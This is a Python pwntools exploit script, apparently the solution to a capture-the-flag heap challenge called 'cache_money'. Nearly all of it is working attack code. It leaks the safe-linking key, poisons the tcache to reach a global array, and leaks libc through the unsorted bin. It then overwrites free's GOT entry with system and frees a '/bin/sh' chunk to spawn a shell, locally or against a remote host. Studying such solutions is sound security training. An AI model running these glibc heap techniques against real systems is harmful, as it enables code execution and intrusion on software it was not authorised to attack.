from pwn import *

context.arch = "amd64"
context.log_level = args.LOG or "info"
exe = "./cache_money"
e = ELF(exe, checksec=False)
libc = ELF(args.LIBC or "/lib/x86_64-linux-gnu/libc.so.6", checksec=False)

FREE_GOT = e.got["free"]
WALLETS  = 0x4040c0
FAKE     = WALLETS + 0x80
UNSORTED_OFF = int(args.OFF or 0x203b20)


class Slots:
    def __init__(self): self.nn = [False] * 16
    def open(self):
        i = self.nn.index(False); self.nn[i] = True; return i
    def close(self, i): self.nn[i] = False
    def zero_range(self, lo, hi):
        for i in range(lo, hi): self.nn[i] = False


def main():
    io = process(exe) if not args.REMOTE else remote(args.HOST, int(args.PORT))
    S = Slots()

    def menu(n):
        io.recvuntil(b">>> "); io.sendline(str(n).encode())
    def open_w(name, size):
        menu(1); io.recvuntil(b"name: "); io.sendline(name)
        io.recvuntil(b"): "); io.sendline(str(size).encode()); return S.open()
    def deposit(idx, data):
        menu(2); io.recvuntil(b"): "); io.sendline(str(idx).encode())
        io.recvuntil(b"data: "); io.send(data)
    def withdraw(idx):
        menu(3); io.recvuntil(b"): "); io.sendline(str(idx).encode())
        io.recvuntil(b"\n    "); return io.recvline()
    def transfer(s, d):
        menu(4); io.recvuntil(b"): "); io.sendline(str(s).encode())
        io.recvuntil(b"): "); io.sendline(str(d).encode())
    def close(idx):
        menu(5); io.recvuntil(b"): "); io.sendline(str(idx).encode()); S.close(idx)

    # safe-link page key + tcache head poison
    wB = open_w(b"B", 0xf0)     # 0
    hB = open_w(b"hB", 0xf0)    # 1
    wA = open_w(b"A", 0xf0)     # 2
    hA = open_w(b"hA", 0xf0)    # 3
    transfer(wB, hB)
    transfer(wA, hA)
    key = u64(withdraw(hB)[:8].ljust(8, b"\x00"))
    log.success("page key = %#x" % key)
    deposit(hA, p64(key ^ WALLETS))

    # libc leak via unsorted bin
    wh = open_w(b"h", 0x100)    # 4
    wi = open_w(b"i", 0x100)    # 5
    fillers = [open_w(b"f", 0x100) for _ in range(7)]   # 6..12
    for s in fillers: close(s)
    transfer(wh, wi)
    arena = u64(withdraw(wi)[:8].ljust(8, b"\x00"))
    if args.REMOTE or args.OFF:
        libc.address = arena - UNSORTED_OFF
    else:
        libc.address = io.libc.address
        log.info("MEASURED UNSORTED_OFF = %#x" % (arena - libc.address))
    system = libc.sym["system"]
    log.success("unsorted leak=%#x  libc=%#x  system=%#x" % (arena, libc.address, system))

    # consume poison -> wallets[]; forge fake wallet; GOT overwrite
    open_w(b"dmy", 0xf0)
    W = open_w(b"W", 0xf0)

    fake = b""
    fake += p64(FAKE)
    fake = fake.ljust(0x80, b"\x00")
    fake += p64(0) + p64(0)
    fake += p64(0)
    fake += p64(FREE_GOT)
    fake += p64(8)
    fake += p64(1)
    deposit(W, fake.ljust(0xf0, b"\x00"))
    S.zero_range(1, 16)

    deposit(0, p64(system))

    wS = open_w(b"/bin/sh", 0x40)
    deposit(wS, b"/bin/sh\x00")
    close(wS)

    io.interactive()


if __name__ == "__main__":
    main()
